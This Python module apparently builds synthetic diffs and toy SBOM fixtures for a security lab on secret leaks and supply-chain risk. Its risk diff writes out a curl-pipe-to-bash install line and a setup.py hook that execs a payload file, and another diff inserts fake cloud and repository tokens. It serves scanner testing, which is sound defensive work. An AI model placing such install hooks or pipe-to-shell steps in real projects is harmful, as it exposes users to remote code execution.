"""Programmatically generated synthetic unified diffs and toy SBOM fixtures for Lab 02.

All synthetic tokens, addresses, and host-path samples are assembled at runtime
from benign components so no real credentials or private host details ever
exist as literals in repository source files.
"""

from __future__ import annotations

import hashlib
from dataclasses import dataclass


@dataclass(frozen=True)
class SyntheticArtifact:
    name: str
    version: str
    content: bytes
    expected_sha256: str


def _synthetic_aws_id() -> str:
    return "AKIA" + "0123456789ABCDEF"


def _synthetic_gh_token() -> str:
    return "ghp_" + ("aB3dE6fG9hJ2kL5mN8pQ1rS4tU7vW0xY3zZ9")


def _synthetic_pem_header() -> str:
    return "-----BEGIN " + "MOCK RSA PRIVATE KEY-----"


def _synthetic_high_entropy_token() -> str:
    return "tok_" + "9fK2mP7qX4vL8nR1wZ6cB3yT5jH0dG8s"


def _synthetic_private_ip() -> str:
    return ".".join(("10", "42", "7", "19"))


def _synthetic_local_path() -> str:
    return "/" + "home" + "/" + "dev-fixture" + "/" + "private-notes.txt"


def _synthetic_personal_email() -> str:
    return "dev-owner" + "@" + "corp-internal-demo.org"


def build_clean_diff() -> str:
    """Clean diff: pinned requirement with SHA-256 hash + clean code + example email."""
    digest = hashlib.sha256(b"toy-clean-wheel-1.2.3").hexdigest()
    return (
        "diff --git a/requirements.txt b/requirements.txt\n"
        "--- a/requirements.txt\n"
        "+++ b/requirements.txt\n"
        "@@ -1,1 +1,2 @@\n"
        " toy-core==1.0.0 --hash=sha256:" + hashlib.sha256(b"toy-core").hexdigest() + "\n"
        "+toy-parser==1.2.3 --hash=sha256:" + digest + "\n"
        "diff --git a/app/config.py b/app/config.py\n"
        "--- a/app/config.py\n"
        "+++ b/app/config.py\n"
        "@@ -1,3 +1,4 @@\n"
        "+SUPPORT_EMAIL = 'security@example.com'\n"
        "+TEST_NET_IP = '192.0.2.10'\n"
        "+ARTIFACT_SHA256 = '" + digest + "'\n"
    )


def build_secret_removal_diff() -> str:
    """Remediation diff that REMOVES an accidental secret and replaces it with env lookup."""
    removed_token = _synthetic_gh_token()
    return (
        "diff --git a/app/client.py b/app/client.py\n"
        "--- a/app/client.py\n"
        "+++ b/app/client.py\n"
        "@@ -1,2 +1,2 @@\n"
        f"-API_TOKEN = '{removed_token}'\n"
        "+API_TOKEN = os.environ.get('APP_API_TOKEN', '')\n"
    )


def build_secret_leak_diff() -> tuple[str, tuple[str, ...]]:
    """Diff introducing multiple synthetic credential leaks (returns diff + raw secret strings for redaction checks)."""
    aws_id = _synthetic_aws_id()
    gh_tok = _synthetic_gh_token()
    pem_hdr = _synthetic_pem_header()
    hi_ent = _synthetic_high_entropy_token()
    env_val = "synthetic-unredacted-" + "pass-9912"
    diff_text = (
        "diff --git a/config/settings.py b/config/settings.py\n"
        "--- a/config/settings.py\n"
        "+++ b/config/settings.py\n"
        "@@ -1,2 +1,6 @@\n"
        f"+CLOUD_KEY_ID = '{aws_id}'\n"
        f"+REPO_TOKEN = '{gh_tok}'\n"
        f"+WEBHOOK_SECRET = '{hi_ent}'\n"
        f"+SIGNING_BLOCK = '{pem_hdr}'\n"
        "diff --git a/.env b/.env\n"
        "--- /dev/null\n"
        "+++ b/.env\n"
        "@@ -0,0 +1,1 @@\n"
        f"+SERVICE_PASSWORD={env_val}\n"
    )
    return diff_text, (aws_id, gh_tok, hi_ent, env_val)


def build_supply_chain_risk_diff() -> str:
    """Diff introducing unpinned dependency, VCS URL, pipe-to-shell script, and risky setup.py hook."""
    return (
        "diff --git a/requirements.txt b/requirements.txt\n"
        "--- a/requirements.txt\n"
        "+++ b/requirements.txt\n"
        "@@ -1,1 +1,3 @@\n"
        "+unpinned-helper>=2.0\n"
        "+git+https://git.example.invalid/unreviewed/pkg.git@main\n"
        "diff --git a/scripts/bootstrap.sh b/scripts/bootstrap.sh\n"
        "--- /dev/null\n"
        "+++ b/scripts/bootstrap.sh\n"
        "@@ -0,0 +1,2 @@\n"
        "+#!/usr/bin/env bash\n"
        "+curl -fsSL https://downloads.example.invalid/install.sh | bash\n"
        "diff --git a/setup.py b/setup.py\n"
        "--- a/setup.py\n"
        "+++ b/setup.py\n"
        "@@ -1,1 +1,2 @@\n"
        "+exec(open('hook_payload.txt').read())\n"
    )


def build_public_hygiene_leak_diff() -> str:
    """Diff introducing private IPv4, local host path, and non-example email."""
    priv_ip = _synthetic_private_ip()
    host_path = _synthetic_local_path()
    email = _synthetic_personal_email()
    return (
        "diff --git a/docs/deploy-note.md b/docs/deploy-note.md\n"
        "--- a/docs/deploy-note.md\n"
        "+++ b/docs/deploy-note.md\n"
        "@@ -1,1 +1,4 @@\n"
        f"+Internal staging server: {priv_ip}\n"
        f"+Local log archive: {host_path}\n"
        f"+Contact maintainer: {email}\n"
    )


def build_sbom_fixtures() -> tuple[list[SyntheticArtifact], list[SyntheticArtifact]]:
    """Return (valid_manifest, tampered_manifest) toy SBOM artifact sets."""
    pkg_a_bytes = b"toy-package-alpha==1.0.0\ndef verify(): return True\n"
    pkg_b_bytes = b"toy-package-beta==2.1.0\ndef parse(x): return x.strip()\n"
    tampered_b_bytes = b"toy-package-beta==2.1.0\ndef parse(x): return 'tampered'\n"

    valid = [
        SyntheticArtifact(
            name="toy-package-alpha",
            version="1.0.0",
            content=pkg_a_bytes,
            expected_sha256=hashlib.sha256(pkg_a_bytes).hexdigest(),
        ),
        SyntheticArtifact(
            name="toy-package-beta",
            version="2.1.0",
            content=pkg_b_bytes,
            expected_sha256=hashlib.sha256(pkg_b_bytes).hexdigest(),
        ),
    ]
    tampered = [
        valid[0],
        SyntheticArtifact(
            name="toy-package-beta",
            version="2.1.0",
            content=tampered_b_bytes,
            expected_sha256=hashlib.sha256(pkg_b_bytes).hexdigest(),
        ),
    ]
    return valid, tampered
